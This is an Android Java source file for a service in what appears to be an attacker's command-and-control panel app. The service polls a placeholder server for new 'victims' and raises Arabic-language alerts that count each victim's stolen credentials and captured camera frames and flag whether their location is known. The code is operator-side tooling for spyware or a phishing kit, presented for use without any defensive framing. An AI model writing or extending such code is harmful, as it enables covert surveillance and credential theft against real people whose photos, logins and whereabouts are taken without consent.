package com.panel.c2;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.media.RingtoneManager;
import android.os.Build;
import android.os.IBinder;

import androidx.core.app.NotificationCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public class NotifService extends Service {
    private static final String SERVER = "https://your-server.com";
    private static final String CH = "new_victim";
    private static final int NOTIF_ID = 500;

    private Thread worker;
    private volatile boolean running = true;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        NotificationChannel ch = new NotificationChannel(
                CH, "نشاط جديد", NotificationManager.IMPORTANCE_HIGH);
        ch.enableVibration(true);
        ch.setSound(RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION));
        ((NotificationManager) getSystemService(NOTIFICATION_SERVICE)).createNotificationChannel(ch);

        Notification n = new NotificationCompat.Builder(this, CH)
                .setContentTitle("قيد التشغيل")
                .setContentText("يراقب الضحايا")
                .setSmallIcon(android.R.drawable.ic_dialog_info)
                .setOngoing(true)
                .build();

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(1, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, n);
        }

        worker = new Thread(this::loop);
        worker.start();
        return START_STICKY;
    }

    private void loop() {
        while (running) {
            try {
                String resp = httpGet(SERVER + "/api/new");
                JSONArray arr = new JSONArray(resp);
                for (int i = 0; i < arr.length(); i++) {
                    JSONObject v = arr.getJSONObject(i);
                    notifyVictim(v);
                }
            } catch (Exception e) { e.printStackTrace(); }

            try { Thread.sleep(8000); } catch (InterruptedException e) { break; }
        }
    }

    private void notifyVictim(JSONObject v) {
        try {
            String id = v.getString("id");
            int creds = v.getInt("credsCount");
            int frames = v.getInt("framesCount");
            int newFrames = v.getInt("newFrames");
            boolean hasLoc = v.optBoolean("hasLocation", false);

            StringBuilder text = new StringBuilder();
            if (creds > 0) text.append("بيانات: ").append(creds).append("  ");
            if (newFrames > 0) text.append("صور جديدة: ").append(newFrames);
            else text.append("صور: ").append(frames);
            if (hasLoc) text.append("  📍");

            Intent open = new Intent(this, VictimActivity.class);
            open.putExtra("id", id);
            open.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            PendingIntent pi = PendingIntent.getActivity(this, id.hashCode(), open,
                    PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);

            Notification n = new NotificationCompat.Builder(this, CH)
                    .setContentTitle("ضحية: " + id)
                    .setContentText(text.toString())
                    .setSmallIcon(android.R.drawable.ic_dialog_alert)
                    .setAutoCancel(true)
                    .setContentIntent(pi)
                    .build();

            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            nm.notify(NOTIF_ID + id.hashCode(), n);
        } catch (Exception e) { e.printStackTrace(); }
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }

    @Override
    public void onDestroy() {
        running = false;
        if (worker != null) worker.interrupt();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}